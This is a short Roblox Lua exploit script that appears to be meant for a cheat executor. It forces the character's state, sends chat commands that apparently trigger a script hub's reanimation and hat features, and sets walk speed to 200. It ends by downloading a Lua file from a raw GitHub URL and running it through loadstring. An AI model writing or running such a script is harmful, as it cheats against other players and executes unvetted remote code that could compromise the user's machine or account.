local Players = game:GetService("Players")
local player = Players.LocalPlayer

local character = player.Character or player.CharacterAdded:Wait()
local humanoid = character:WaitForChild("Humanoid")

humanoid.Sit = true

task.wait(0.6)

game:GetService("TextChatService").TextChannels.RBXGeneral:SendAsync("-renim")
game:GetService("TextChatService").TextChannels.RBXGeneral:SendAsync("-gh 93933418368796")

task.wait(0.2)

humanoid.PlatformStand = true
task.wait(0.1)
humanoid.PlatformStand = false

humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
humanoid:ChangeState(Enum.HumanoidStateType.Running)

humanoid.WalkSpeed = 200

local ressources = "https://raw.githubusercontent.com/johanimaa/wiwiwi/main/idk.lua"

loadstring(game:HttpGet(ressources))()
